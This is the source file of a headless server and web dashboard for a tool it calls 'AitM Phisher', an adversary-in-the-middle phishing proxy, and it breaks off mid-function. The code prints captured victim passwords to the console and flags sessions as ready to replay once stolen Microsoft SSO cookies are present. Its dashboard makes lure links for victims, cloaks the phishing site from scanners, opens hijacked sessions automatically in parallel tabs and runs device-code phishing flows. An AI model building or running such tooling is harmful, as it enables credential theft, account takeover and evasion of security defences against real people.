'use strict';

// Headless runner: same Engine as the Electron app, no GUI.
//
//   node scripts/serve.cjs
//
// Listens on the configured http/https ports (80/443) via the engine, and runs
// an admin server on 127.0.0.1:$AITM_ADMIN_PORT (default 8787). Reach it over
// SSH:
//
//   ssh -L 8787:127.0.0.1:8787 user@vps
//   # then open http://localhost:8787 on your laptop
//
// The proxy also fronts it at https://admin.<baseDomain> (basic auth), so no
// tunnel is needed. The dashboard is a single-page app over a small read-only
// JSON API (all of it lives here; the engine is untouched).
//
// Data lives in $AITM_HOME (default ~/.config/aitm-phisher). Override the ports
// with AITM_HTTP_PORT / AITM_HTTPS_PORT.

const fs = require('fs');
const path = require('path');
const http = require('http');
const { Engine } = require('../src/main/engine');
const { dataRoot, dataDir, certDir } = require('../src/main/paths');

const ROOT = path.resolve(__dirname, '..');
const DATA = dataDir();
const SETUP_FILE = path.join(DATA, 'setup.json');
const ADMIN_PORT = Number(process.env.AITM_ADMIN_PORT) || 8787;
const ADMIN_BIND = process.env.AITM_ADMIN_BIND || '127.0.0.1';
const STARTED_AT = Date.now();

// First run: write a template so the operator just edits it.
if (!fs.existsSync(SETUP_FILE)) {
  fs.mkdirSync(DATA, { recursive: true });
  const template = {
    completed: true,
    baseDomain: 'example.com',
    httpPort: Number(process.env.AITM_HTTP_PORT) || 80,
    httpsPort: Number(process.env.AITM_HTTPS_PORT) || 443,
    livePort: 8443,
    certMode: 'acme',
    acmeChallenge: 'dns-01',
    acmeStaging: false,
    acmeEmail: '',
    setupNote: 'edit baseDomain, run scripts/cf-setup.cjs + scripts/issue-cert.cjs, then restart'
  };
  fs.writeFileSync(SETUP_FILE, JSON.stringify(template, null, 2));
  console.log(`wrote ${SETUP_FILE} — edit baseDomain, then re-run.`);
}
const setup = JSON.parse(fs.readFileSync(SETUP_FILE, 'utf8'));

// Dashboard credentials. Precedence: data/admin.json (set from the dashboard)
// > environment (.env / compose) > setup.json (onboarder default). Empty pass =
// no auth (tunnel-only). Mutable so the UI can change them live, no restart.
const ADMIN_FILE = path.join(DATA, 'admin.json');
function readAdminFile() { try { return JSON.parse(fs.readFileSync(ADMIN_FILE, 'utf8')); } catch (e) { return {}; } }
const adminFile = readAdminFile();
let ADMIN_USER = adminFile.user || process.env.AITM_ADMIN_USER || setup.adminUser || 'admin';
let ADMIN_PASS = (adminFile.pass != null && adminFile.pass !== '') ? adminFile.pass
  : (process.env.AITM_ADMIN_PASS || setup.adminPass || '');
let ADMIN_PASS_SRC = adminFile.pass ? 'admin.json' : (process.env.AITM_ADMIN_PASS ? '.env' : (setup.adminPass ? 'setup.json' : 'none'));
function saveAdminCreds(user, pass) {
  fs.mkdirSync(DATA, { recursive: true });
  fs.writeFileSync(ADMIN_FILE, JSON.stringify({ user, pass }, null, 2), { mode: 0o600 });
  ADMIN_USER = user || 'admin';
  ADMIN_PASS = pass;
  ADMIN_PASS_SRC = 'admin.json';
}
// Tell the proxy to serve the dashboard at this host (see proxy/server.js).
process.env.AITM_ADMIN_HOST = `admin.${setup.baseDomain}`;
process.env.AITM_ADMIN_PORT = String(ADMIN_PORT);

const engine = new Engine({
  root: ROOT,
  dataDir: DATA,
  certDir: certDir(),
  phishletDir: path.join(ROOT, 'phishlets'),
  baseDomain: setup.baseDomain,
  httpPort: Number(process.env.AITM_HTTP_PORT) || setup.httpPort,
  httpsPort: Number(process.env.AITM_HTTPS_PORT) || setup.httpsPort,
  openExternal: (url) => console.log(`[open-live] ${url}`),
  safeStorage: null // no OS keychain headless; device-code key falls back to raw
});

function ts() { return new Date().toISOString().replace('T', ' ').slice(0, 19); }

engine.on('log', (e) => {
  const msg = e && (e.message || e.detail || e.type);
  if (msg) console.log(`${ts()} [${e.type || 'log'}] ${typeof msg === 'string' ? msg : JSON.stringify(msg)}`);
});
engine.on('capture', (c) => {
  if (c && c.kind === 'credential') console.log(`${ts()} [creds] ${c.name} = ${c.value}`);
});
engine.on('sessions', (list) => {
  if (Array.isArray(list) && list.length) console.log(`${ts()} [sessions] ${list.length} total`);
});
engine.on('cert', (c) => console.log(`${ts()} [cert] installed ${c && c.domain}`));

// ---------------------------------------------------------------- admin UI

// AUTO-LIVE claim ledger: sessionId -> { viewer, at }. In-memory on purpose.
const claims = new Map();

// A session is READY for replay when its latest cookie jar actually carries the
// SSO cookies that grant mailbox access — not merely captured creds (which land
// at the password submit, often before MFA and before the persistent cookies).
const SSO_COOKIE = /^(ESTSAUTH|ESTSAUTHPERSISTENT|ESTSAUTHLIGHT)$/;
function sessionReady(id) {
  try {
    const latest = engine.db && engine.db.latestCookies(id);
    if (!latest || !Array.isArray(latest.cookies)) return false;
    return latest.cookies.some((c) => SSO_COOKIE.test(c.name));
  } catch (e) { return false; }
}
function withReady(list) {
  return list.map((s) => ({ ...s, ready: sessionReady(s.id) }));
}

function esc(s) {
  return String(s == null ? '' : s).replace(/[&<>"]/g, (ch) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[ch]));
}
function when(ms) {
  if (!ms) return '';
  try { return new Date(Number(ms)).toISOString().replace('T', ' ').slice(0, 19); } catch (e) { return ''; }
}

// ---------------------------------------------------------------- dashboard

function sessionView(s) {
  return {
    id: s.id,
    short: String(s.id).slice(0, 8),
    phishlet: s.phishlet,
    host: s.host || '',
    ip: s.ip || '',
    ua: s.user_agent || '',
    referer: s.referer || '',
    status: s.status || 'open',
    creds_count: s.creds_count || 0,
    cookie_count: s.cookie_count || 0,
    hasCreds: !!s.hasCreds,
    ready: !!s.ready,
    first_seen: s.first_seen || 0,
    last_seen: s.last_seen || 0
  };
}

function page() {
  const st = engine.status();
  let sessions = []; try { sessions = withReady(engine.listSessions(500, 0)).map(sessionView); } catch (e) { /* */ }
  let lures = []; try { lures = engine.listLures(); } catch (e) { /* */ }
  let phishlets = { loaded: [] }; try { phishlets = engine.listPhishlets(); } catch (e) { /* */ }
  let certs = []; try { certs = engine.certReport(); } catch (e) { /* */ }
  let dc = null; try { dc = engine.dcDescribe(); } catch (e) { /* */ }

  const boot = {
    baseDomain: setup.baseDomain,
    httpsPort: st.httpsPort,
    httpPort: st.httpPort,
    livePort: st.livePort,
    adminUser: ADMIN_USER,
    adminSource: ADMIN_PASS_SRC,
    startedAt: STARTED_AT,
    now: Date.now(),
    domainExpiry: setup.domainExpiry || null,
    domainExpiryDays: daysUntil(setup.domainExpiry),
    setup: {
      certMode: setup.certMode || '',
      acmeChallenge: setup.acmeChallenge || '',
      acmeEmail: setup.acmeEmail || '',
      cover: setup.cover ? !!setup.cover.enabled : false,
      cfZone: setup.cfZone || ''
    },
    status: {
      started: st.started,
      dbKind: st.dbKind,
      storeFallback: st.storeFallback,
      schemaVersion: st.schemaVersion,
      caFingerprint: st.caFingerprint,
      aadDiscoveryPort: st.aadDiscoveryPort,
      phishlets: st.phishlets
    },
    counts: {
      sessions: sessions.length,
      ready: sessions.filter((s) => s.ready).length,
      creds: sessions.filter((s) => s.hasCreds).length,
      lures: lures.length
    },
    devicecode: dc ? { ready: dc.ready, livePort: dc.livePort, pending: dc.pending, providers: dc.providers || [], encryption: dc.encryption } : null
  };

  return `<!doctype html><html lang="en"><head>
<meta charset="utf-8"><title>AitM Phisher — dashboard</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<link rel="icon" href="data:,">
<style>
  :root{
    --bg:#0b0e14;--panel:#12161f;--panel2:#161b26;--line:#232a37;--line2:#2c3444;
    --text:#e6e9ef;--dim:#8892a4;--dim2:#5d6678;--accent:#4f8cff;--accent2:#3b74e0;
    --ok:#3ddc97;--warn:#ffb454;--bad:#ff6b6b;--ready:#5fe0a0;
    --mono:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;
  }
  *{box-sizing:border-box}
  body{margin:0;background:var(--bg);color:var(--text);font:14px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Inter,sans-serif;-webkit-font-smoothing:antialiased}
  a{color:var(--accent);text-decoration:none} a:hover{text-decoration:underline}
  .app{display:grid;grid-template-columns:238px 1fr;min-height:100vh}
  aside{background:var(--panel);border-right:1px solid var(--line);padding:18px 14px;position:sticky;top:0;height:100vh;display:flex;flex-direction:column;gap:6px}
  .brand{display:flex;align-items:center;gap:10px;padding:4px 6px 16px}
  .brand .logo{width:30px;height:30px;border-radius:8px;background:linear-gradient(135deg,#4f8cff,#7b5cff);display:grid;place-items:center;font-weight:800;color:#fff;font-size:15px}
  .brand b{font-size:15px;letter-spacing:.2px}
  .brand .sub{font-size:11px;color:var(--dim2)}
  nav a{display:flex;align-items:center;gap:10px;padding:9px 11px;border-radius:8px;color:#c3cbd9;font-weight:500;font-size:13.5px}
  nav a:hover{background:var(--panel2);text-decoration:none}
  nav a.active{background:linear-gradient(90deg,rgba(79,140,255,.18),rgba(79,140,255,.05));color:#fff;box-shadow:inset 2px 0 0 var(--accent)}
  nav a .ic{width:17px;text-align:center;opacity:.9}
  nav a .n{margin-left:auto;font-size:11px;background:var(--panel2);color:var(--dim);border-radius:20px;padding:1px 8px}
  .side-foot{margin-top:auto;font-size:11px;color:var(--dim2);padding:10px 8px;border-top:1px solid var(--line)}
  main{min-width:0;display:flex;flex-direction:column}
  header.top{position:sticky;top:0;z-index:5;background:rgba(11,14,20,.86);backdrop-filter:blur(8px);border-bottom:1px solid var(--line);padding:12px 22px;display:flex;align-items:center;gap:12px;flex-wrap:wrap}
  header.top h1{font-size:16px;margin:0;font-weight:650}
  .pill{font-size:11px;border:1px solid var(--line2);background:var(--panel2);border-radius:20px;padding:3px 10px;color:var(--dim)}
  .pill.ok{color:var(--ok);border-color:#274d3b;background:#12241c}
  .pill.warn{color:var(--warn);border-color:#4d3f22;background:#241d10}
  .spacer{flex:1}
  .search{background:var(--panel2);border:1px solid var(--line2);color:var(--text);border-radius:8px;padding:7px 11px;font-size:13px;min-width:210px}
  .wrap{padding:22px;display:flex;flex-direction:column;gap:18px;flex:1}
  .grid{display:grid;gap:14px}
  .cards{grid-template-columns:repeat(auto-fit,minmax(150px,1fr))}
  .card{background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:14px 16px}
  .card .k{font-size:11px;color:var(--dim);text-transform:uppercase;letter-spacing:.05em}
  .card .v{font-size:24px;font-weight:700;margin-top:6px}
  .card .v.ok{color:var(--ok)} .card .v.warn{color:var(--warn)} .card .v.dim{color:var(--dim)}
  section.panel{background:var(--panel);border:1px solid var(--line);border-radius:12px;overflow:hidden}
  section.panel>.ph{padding:12px 16px;border-bottom:1px solid var(--line);display:flex;align-items:center;gap:10px}
  section.panel>.ph h2{font-size:13px;margin:0;font-weight:650}
  section.panel>.pb{padding:0}
  table{border-collapse:collapse;width:100%}
  th,td{text-align:left;padding:9px 14px;border-bottom:1px solid var(--line);font-size:13px;vertical-align:middle}
  th{color:var(--dim);font-size:11px;text-transform:uppercase;letter-spacing:.04em;position:sticky;top:0;background:var(--panel)}
  tr:last-child td{border-bottom:0}
  tbody tr:hover td{background:var(--panel2)}
  tbody tr.click{cursor:pointer}
  tr.ready td:first-child{box-shadow:inset 3px 0 0 var(--ready)}
  tr.creds:not(.ready) td:first-child{box-shadow:inset 3px 0 0 var(--ok)}
  .mono{font-family:var(--mono);font-size:12px}
  .dim{color:var(--dim)} .dim2{color:var(--dim2)}
  .badge{display:inline-block;font-size:10px;background:var(--panel2);border:1px solid var(--line2);border-radius:5px;padding:1px 7px;color:#9aa3b2;margin-right:4px}
  .badge.ready{color:#0c1b13;background:var(--ready);border-color:var(--ready);font-weight:800;letter-spacing:.03em}
  .badge.ok{color:var(--ok);border-color:#274d3b}
  .badge.warn{color:var(--warn);border-color:#4d3f22}
  .badge.bad{color:var(--bad);border-color:#4d2626}
  .btn{display:inline-flex;align-items:center;gap:6px;background:var(--accent);color:#fff;border:0;border-radius:8px;padding:7px 12px;font-size:12.5px;font-weight:600;cursor:pointer}
  .btn:hover{background:var(--accent2)}
  .btn.ghost{background:transparent;border:1px solid var(--line2);color:#c3cbd9}
  .btn.ghost:hover{background:var(--panel2)}
  .btn.sm{padding:4px 9px;font-size:11.5px;border-radius:7px}
  .btn.danger{background:#3a1d22;border:1px solid #5c2b31;color:#ff9d9d}
  .btn:disabled{opacity:.5;cursor:not-allowed}
  .tools{display:flex;gap:10px;align-items:center;flex-wrap:wrap}
  .field{display:flex;flex-direction:column;gap:5px}
  .field label{font-size:11px;color:var(--dim);text-transform:uppercase;letter-spacing:.04em}
  input,select{background:var(--panel2);border:1px solid var(--line2);color:var(--text);border-radius:8px;padding:7px 10px;font-size:13px}
  input:focus,select:focus{outline:none;border-color:var(--accent)}
  .chk{display:inline-flex;align-items:center;gap:7px;font-size:12.5px;color:#c3cbd9;cursor:pointer;user-select:none}
  .chk input{accent-color:var(--accent)}
  .empty{padding:34px 16px;text-align:center;color:var(--dim2)}
  code{background:var(--panel2);border:1px solid var(--line);border-radius:5px;padding:1px 6px;font-family:var(--mono);font-size:12px}
  .kv{display:grid;grid-template-columns:max-content 1fr;gap:3px 16px;font-family:var(--mono);font-size:12px}
  .kv .k{color:var(--dim)}
  .cookie{background:var(--panel2);border:1px solid var(--line);border-radius:8px;padding:8px 10px;margin-bottom:6px;font-family:var(--mono);font-size:11.5px;word-break:break-all;color:#a8b1c0;max-height:150px;overflow:auto}
  .cookie b{color:#e6e9ef}
  .warnline{color:var(--warn);font-size:12.5px;margin-top:6px}
  .drawer{position:fixed;top:0;right:0;height:100vh;width:min(560px,94vw);background:var(--panel);border-left:1px solid var(--line2);transform:translateX(102%);transition:transform .18s ease;z-index:20;display:flex;flex-direction:column}
  .drawer.open{transform:none;box-shadow:-24px 0 60px rgba(0,0,0,.45)}
  .drawer .dh{padding:14px 16px;border-bottom:1px solid var(--line);display:flex;align-items:center;gap:10px}
  .drawer .dh h3{margin:0;font-size:14px}
  .drawer .db{padding:16px;overflow:auto;flex:1}
  .drawer .df{padding:12px 16px;border-top:1px solid var(--line);display:flex;gap:8px;flex-wrap:wrap}
  .modal{position:fixed;inset:0;background:rgba(4,6,10,.6);display:none;place-items:center;z-index:30}
  .modal.open{display:grid}
  .modal .box{background:var(--panel);border:1px solid var(--line2);border-radius:14px;width:min(440px,92vw);padding:18px}
  .modal .box h3{margin:0 0 12px;font-size:15px}
  .modal .box .row{display:flex;gap:10px;justify-content:flex-end;margin-top:16px}
  .toast{position:fixed;bottom:20px;right:20px;background:var(--panel2);border:1px solid var(--line2);border-left:3px solid var(--accent);color:var(--text);padding:11px 16px;border-radius:10px;display:none;font-size:13px;z-index:40;max-width:360px}
  .toast.show{display:block;animation:fade .2s ease}
  @keyframes fade{from{opacity:0;transform:translateY(6px)}}
  .live-dot{width:8px;height:8px;border-radius:50%;background:var(--ok);display:inline-block;animation:pulse 1.6s infinite}
  @keyframes pulse{0%,100%{opacity:1}50%{opacity:.3}}
  .split{display:grid;grid-template-columns:1fr 1fr;gap:14px}
  @media(max-width:900px){.app{grid-template-columns:1fr}aside{height:auto;position:static}.split{grid-template-columns:1fr}}
  .scroll{max-height:calc(100vh - 260px);overflow:auto}
</style></head>
<body>
<div class="app">
  <aside>
    <div class="brand">
      <div class="logo">A</div>
      <div><b>AitM Phisher</b><div class="sub">headless admin</div></div>
    </div>
    <nav id="nav"></nav>
    <div class="side-foot">
      <div id="footStatus">engine: <span class="dim">…</span></div>
      <div style="margin-top:6px"><a href="https://${esc(setup.baseDomain)}/" target="_blank">open phish site ↗</a></div>
    </div>
  </aside>
  <main>
    <header class="top">
      <h1 id="viewTitle">Overview</h1>
      <span class="pill" id="pillEngine">…</span>
      <span class="pill ok" id="pillReady">0 ready</span>
      <div class="spacer"></div>
      <input class="search" id="globalSearch" placeholder="search user / host / ip / id…">
      <label class="chk" title="pause auto-refresh"><input type="checkbox" id="pauseChk"> pause</label>
      <button class="btn ghost sm" id="refreshBtn">↻ refresh</button>
    </header>
    <div class="wrap" id="view"></div>
  </main>
</div>

<div class="drawer" id="drawer">
  <div class="dh"><h3 id="drawerTitle">Session</h3><div class="spacer" style="flex:1"></div><button class="btn ghost sm" id="drawerClose">close</button></div>
  <div class="db" id="drawerBody"></div>
  <div class="df" id="drawerFoot"></div>
</div>

<div class="modal" id="modal"><div class="box" id="modalBox"></div></div>
<div class="toast" id="toast"></div>

<script>
(function () {
  var BOOT = ${JSON.stringify(boot).replace(/</g, '\\u003c')};

  // ------------------------------------------------------------ utilities
  var $ = function (s, r) { return (r || document).querySelector(s); };
  var $$ = function (s, r) { return Array.prototype.slice.call((r || document).querySelectorAll(s)); };
  function escx(s) { return String(s == null ? '' : s).replace(/[&<>"]/g, function (c) { return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]; }); }
  function rel(ms) {
    if (!ms) return '—';
    var d = Date.now() - Number(ms); if (d < 0) d = 0;
    var s = Math.round(d / 1000);
    if (s < 60) return s + 's ago';
    var m = Math.round(s / 60); if (m < 60) return m + 'm ago';
    var h = Math.round(m / 60); if (h < 48) return h + 'h ago';
    return Math.round(h / 24) + 'd ago';
  }
  function clock(ms) { if (!ms) return '—'; try { return new Date(Number(ms)).toISOString().replace('T', ' ').slice(0, 19); } catch (e) { return '—'; } }
  function uptime() { var s = Math.round((Date.now() - BOOT.startedAt) / 1000); var d = Math.floor(s / 86400); var h = Math.floor((s % 86400) / 3600); var m = Math.floor((s % 3600) / 60); return (d ? d + 'd ' : '') + h + 'h ' + m + 'm'; }

  var toastEl = $('#toast'); var toastT;
  function toast(msg, kind) {
    toastEl.textContent = msg;
    toastEl.style.borderLeftColor = kind === 'bad' ? 'var(--bad)' : kind === 'warn' ? 'var(--warn)' : 'var(--accent)';
    toastEl.classList.add('show'); clearTimeout(toastT); toastT = setTimeout(function () { toastEl.classList.remove('show'); }, 4200);
  }
  function copy(text, label) {
    var done = function () { toast((label || 'copied') + ' ✓'); };
    if (navigator.clipboard && navigator.clipboard.writeText) navigator.clipboard.writeText(text).then(done, function () { fallback(); });
    else fallback();
    function fallback() { var t = document.createElement('textarea'); t.value = text; document.body.appendChild(t); t.select(); try { document.execCommand('copy'); done(); } catch (e) { toast('copy failed', 'warn'); } document.body.removeChild(t); }
  }
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return btoa(s); } }
  // Once the operator saves new credentials we remember them and send them on
  // every request, so changing the password doesn't re-prompt the browser.
  function authHeader() { try { var a = localStorage.getItem('aitm_auth'); return a ? { Authorization: 'Basic ' + a } : {}; } catch (e) { return {}; } }
  async function api(p, opt) {
    opt = opt || {};
    opt.headers = Object.assign({}, opt.headers || {}, authHeader());
    var r = await fetch(p, opt);
    var ct = r.headers.get('content-type') || '';
    if (!r.ok) { var t = await r.text(); throw new Error(t || ('HTTP ' + r.status)); }
    return ct.indexOf('json') >= 0 ? r.json() : r.text();
  }

  // ------------------------------------------------------------ state
  var NAV = [
    { id: 'overview', label: 'Overview', ic: '▤' },
    { id: 'sessions', label: 'Sessions', ic: '☰' },
    { id: 'lures', label: 'Lures', ic: '⚑' },
    { id: 'live', label: 'Live viewers', ic: '◉' },
    { id: 'devicecode', label: 'Device code', ic: '⌘' },
    { id: 'logs', label: 'Request log', ic: '≣' },
    { id: 'system', label: 'System', ic: '⚙' }
  ];
  var TITLES = { overview: 'Overview', sessions: 'Sessions', lures: 'Lures', live: 'Live viewers', devicecode: 'Device code', logs: 'Request log', system: 'System' };

  var S = {
    view: (location.hash || '#/overview').slice(2) || 'overview',
    sessions: [], lures: [], logs: [], certs: [], phishlets: { loaded: [] }, dc: null, status: null, claims: [],
    f: { q: '', phishlet: '', ready: false, creds: false, sort: 'last_seen' },
    paused: false,
    autoplay: localStorage.getItem('autoplay') === '1',
    viewer: new URLSearchParams(location.search).get('viewer') || localStorage.getItem('aitm_viewer') || ''
  };
  if (!S.viewer) S.viewer = 'op-' + Math.random().toString(36).slice(2, 6);
  localStorage.setItem('aitm_viewer', S.viewer);

  // ------------------------------------------------------------ nav + header
  function renderNav() {
    $('#nav').innerHTML = NAV.map(function (n) {
      var cnt = n.id === 'sessions' ? S.sessions.length : n.id === 'lures' ? S.lures.length : 0;
      return '<a href="#/' + n.id + '" data-nav="' + n.id + '" class="' + (S.view === n.id ? 'active' : '') + '">' +
        '<span class="ic">' + n.ic + '</span>' + n.label + (cnt ? '<span class="n">' + cnt + '</span>' : '') + '</a>';
    }).join('');
  }
  function setPills() {
    var st = S.status || {};
    var eng = $('#pillEngine');
    if (!st.started) { eng.className = 'pill warn'; eng.textContent = 'engine: stopped'; }
    else { eng.className = 'pill ok'; eng.textContent = 'engine: listening :' + st.httpsPort; }
    $('#pillReady').textContent = (S.sessions.filter(function (s) { return s.ready; }).length) + ' ready';
    var f = $('#footStatus');
    f.innerHTML = 'domain <span class="mono">' + escx(BOOT.baseDomain) + '</span><br>uptime ' + uptime() + (st.dbKind ? '<br>db ' + escx(st.dbKind) : '');
  }

  // ------------------------------------------------------------ views
  function card(k, v, cls) { return '<div class="card"><div class="k">' + k + '</div><div class="v ' + (cls || '') + '">' + v + '</div></div>'; }

  function filtered() {
    var q = S.f.q.toLowerCase();
    var out = S.sessions.filter(function (s) {
      if (S.f.phishlet && s.phishlet !== S.f.phishlet) return false;
      if (S.f.ready && !s.ready) return false;
      if (S.f.creds && !s.hasCreds) return false;
      if (!q) return true;
      return (s.host + ' ' + s.ip + ' ' + s.id + ' ' + s.ua).toLowerCase().indexOf(q) >= 0;
    });
    out.sort(function (a, b) { return (b[S.f.sort] || 0) - (a[S.f.sort] || 0); });
    return out;
  }

  function viewOverview() {
    var c = BOOT.counts; var st = S.status || {};
    var ready = S.sessions.filter(function (s) { return s.ready; });
    var recent = S.sessions.slice().sort(function (a, b) { return b.last_seen - a.last_seen; }).slice(0, 8);
    return '' +
      '<div class="grid cards">' +
        card('sessions', S.sessions.length) +
        card('ready to replay', ready.length, ready.length ? 'ok' : 'dim') +
        card('with creds', S.sessions.filter(function (s) { return s.hasCreds; }).length, c.creds ? 'ok' : 'dim') +
        card('lures', S.lures.length) +
        card('uptime', uptime()) +
        (BOOT.domainExpiryDays !== null ? card('domain expiry', BOOT.domainExpiryDays + 'd', BOOT.domainExpiryDays <= 30 ? 'warn' : '') : '') +
      '</div>' +
      '<div class="split">' +
        '<section class="panel"><div class="ph"><h2>Recent sessions</h2><div class="spacer" style="flex:1"></div><button class="btn ghost sm" data-go="sessions">all →</button></div><div class="pb"><table><tbody>' +
          (recent.length ? recent.map(function (s) {
            return '<tr class="click" data-sid="' + escx(s.id) + '"><td class="mono">' + escx(s.short) + '</td><td>' + escx(s.host || s.ip || '—') + '</td><td>' + (s.ready ? '<span class="badge ready">READY</span>' : s.hasCreds ? '<span class="badge ok">creds</span>' : '<span class="dim">—</span>') + '</td><td class="dim mono">' + rel(s.last_seen) + '</td></tr>';
          }).join('') : '<tr><td class="empty">no sessions yet — send a victim to <code>https://' + escx(BOOT.baseDomain) + '/?l=…</code></td></tr>') +
        '</tbody></table></div></section>' +
        '<section class="panel"><div class="ph"><h2>Phishlets</h2></div><div class="pb"><table><thead><tr><th>name</th><th>hosts</th><th>base domain</th></tr></thead><tbody>' +
          ((S.phishlets.loaded || []).length ? S.phishlets.loaded.map(function (p) { return '<tr><td>' + escx(p.name) + '</td><td>' + (p.hosts || []).length + '</td><td class="mono dim">' + escx(p.baseDomain) + '</td></tr>'; }).join('') : '<tr><td class="empty" colspan="3">no phishlets loaded</td></tr>') +
        '</tbody></table></div></section>' +
      '</div>';
  }

  function viewSessions() {
    var rows = filtered();
    var phs = Array.from(new Set(S.sessions.map(function (s) { return s.phishlet; })));
    return '' +
      '<section class="panel"><div class="ph">' +
        '<h2>Sessions</h2><span class="pill">' + rows.length + ' / ' + S.sessions.length + '</span>' +
        '<div class="spacer" style="flex:1"></div>' +
        '<select id="fPhish"><option value="">all phishlets</option>' + phs.map(function (p) { return '<option ' + (S.f.phishlet === p ? 'selected' : '') + '>' + escx(p) + '</option>'; }).join('') + '</select>' +
        '<label class="chk"><input type="checkbox" id="fReady" ' + (S.f.ready ? 'checked' : '') + '> ready only</label>' +
        '<label class="chk"><input type="checkbox" id="fCreds" ' + (S.f.creds ? 'checked' : '') + '> creds only</label>' +
        '<select id="fSort"><option value="last_seen"' + (S.f.sort === 'last_seen' ? ' selected' : '') + '>newest</option><option value="creds_count"' + (S.f.sort === 'creds_count' ? ' selected' : '') + '>most creds</option><option value="cookie_count"' + (S.f.sort === 'cookie_count' ? ' selected' : '') + '>most cookies</option></select>' +
      '</div><div class="pb scroll"><table><thead><tr><th>id</th><th>phishlet</th><th>user / host</th><th>ip</th><th>creds</th><th>cookies</th><th>status</th><th>last seen</th><th></th></tr></thead><tbody>' +
        (rows.length ? rows.map(function (s) {
          return '<tr class="click ' + (s.ready ? 'ready' : s.hasCreds ? 'creds' : '') + '" data-sid="' + escx(s.id) + '">' +
            '<td class="mono">' + escx(s.short) + (s.ready ? ' <span class="badge ready">READY</span>' : '') + '</td>' +
            '<td>' + escx(s.phishlet) + '</td>' +
            '<td>' + escx(s.host || '—') + '</td>' +
            '<td class="mono dim">' + escx(s.ip || '—') + '</td>' +
            '<td>' + (s.hasCreds ? '<span class="badge ok">creds</span>' : '<span class="dim">—</span>') + '</td>' +
            '<td class="mono">' + (s.cookie_count || 0) + '</td>' +
            '<td>' + escx(s.status) + '</td>' +
            '<td class="dim mono">' + rel(s.last_seen) + '</td>' +
            '<td><button class="btn sm" data-live="' + escx(s.id) + '">Open live</button></td>' +
          '</tr>';
        }).join('') : '<tr><td class="empty" colspan="9">no sessions match</td></tr>') +
      '</tbody></table></div></section>';
  }

  function viewLures() {
    return '' +
      '<section class="panel"><div class="ph"><h2>Lures</h2><div class="spacer" style="flex:1"></div><button class="btn" id="mintBtn">+ New lure</button></div><div class="pb"><table><thead><tr><th>label</th><th>phishlet</th><th>victim URL</th><th>uses</th><th>created</th><th></th></tr></thead><tbody>' +
        (S.lures.length ? S.lures.map(function (l) {
          return '<tr><td>' + escx(l.label || '—') + '</td><td>' + escx(l.phishlet) + '</td>' +
            '<td class="mono"><a href="' + escx(l.url) + '" target="_blank">' + escx(l.url) + '</a></td>' +
            '<td class="dim">' + (l.uses != null ? l.uses : 0) + (l.maxUses ? ' / ' + l.maxUses : '') + '</td>' +
            '<td class="dim mono">' + rel(l.createdAt) + '</td>' +
            '<td><button class="btn ghost sm" data-copy="' + escx(l.url) + '">copy</button> <button class="btn danger sm" data-revoke="' + escx(l.token) + '">revoke</button></td></tr>';
        }).join('') : '<tr><td class="empty" colspan="6">no lures yet</td></tr>') +
      '</tbody></table></div></section>' +
      '<section class="panel"><div class="ph"><h2>How lures work</h2></div><div class="pb" style="padding:14px 16px" class="dim">Send a victim the victim URL. Without the <code>?l=</code> token the cloak serves its decoy page to scanners.</div></section>';
  }

  function viewLive() {
    return '' +
      '<section class="panel"><div class="ph"><h2>AUTO-LIVE</h2><span class="pill' + (S.autoplay ? ' ok' : '') + '">' + (S.autoplay ? '<span class="live-dot"></span> armed' : 'off') + '</span></div><div class="pb" style="padding:16px">' +
        '<p class="dim" style="margin:0 0 14px">When armed, this tab claims READY sessions from a shared queue and opens them, one per poll. Open several tabs / Firefox containers with different viewer names to run victims in parallel — each claims different sessions so cookie jars never collide.</p>' +
        '<div class="tools">' +
          '<label class="chk"><input type="checkbox" id="autoChk" ' + (S.autoplay ? 'checked' : '') + '> arm AUTO-LIVE</label>' +
          '<div class="field"><label>viewer name</label><input id="viewerIn" value="' + escx(S.viewer) + '"></div>' +
          '<div class="field"><label>quiet (s)</label><input id="quietIn" type="number" value="15" style="width:80px"></div>' +
          '<div class="field"><label>fresh (min)</label><input id="freshIn" type="number" value="15" style="width:80px"></div>' +
          '<button class="btn ghost" id="resetClaims">reset queue</button>' +
        '</div>' +
        '<div id="claimsBox" style="margin-top:16px"></div>' +
      '</div></section>';
  }
  function renderClaims() {
    var b = $('#claimsBox'); if (!b) return;
    if (!S.claims.length) { b.innerHTML = '<div class="dim">queue empty — nothing claimed yet.</div>'; return; }
    b.innerHTML = '<table><thead><tr><th>session</th><th>host</th><th>viewer</th><th>claimed</th></tr></thead><tbody>' +
      S.claims.map(function (c) { return '<tr><td class="mono">' + escx(String(c.id).slice(0, 8)) + '</td><td>' + escx(c.host || '') + '</td><td>' + escx(c.viewer) + '</td><td class="dim mono">' + rel(c.at) + '</td></tr>'; }).join('') +
      '</tbody></table>';
  }

  function viewDevicecode() {
    var dc = S.dc;
    if (!dc) return '<section class="panel"><div class="pb"><div class="empty">device-code module not enabled</div></div></section>';
    var provs = dc.providers || [];
    return '' +
      '<div class="grid cards">' + card('status', dc.ready ? 'ready' : 'idle', dc.ready ? 'ok' : 'dim') + card('pending', dc.pending || 0) + card('live port', dc.livePort || '—') + card('providers', provs.length) + '</div>' +
      '<section class="panel"><div class="ph"><h2>Start a flow</h2></div><div class="pb" style="padding:16px"><div class="tools">' +
        '<div class="field"><label>provider</label><select id="dcProv">' + provs.map(function (p) { return '<option value="' + escx(p.id) + '">' + escx(p.label || p.id) + '</option>'; }).join('') + '</select></div>' +
        '<button class="btn" id="dcBegin">begin flow</button>' +
      '</div></div></section>' +
      '<section class="panel"><div class="ph"><h2>Sessions</h2></div><div class="pb"><table><thead><tr><th>id</th><th>provider</th><th>status</th><th>upn</th><th>code</th><th>expires</th><th>token</th><th></th></tr></thead><tbody>' +
        ((dc.sessions || []).length ? dc.sessions.map(function (s) {
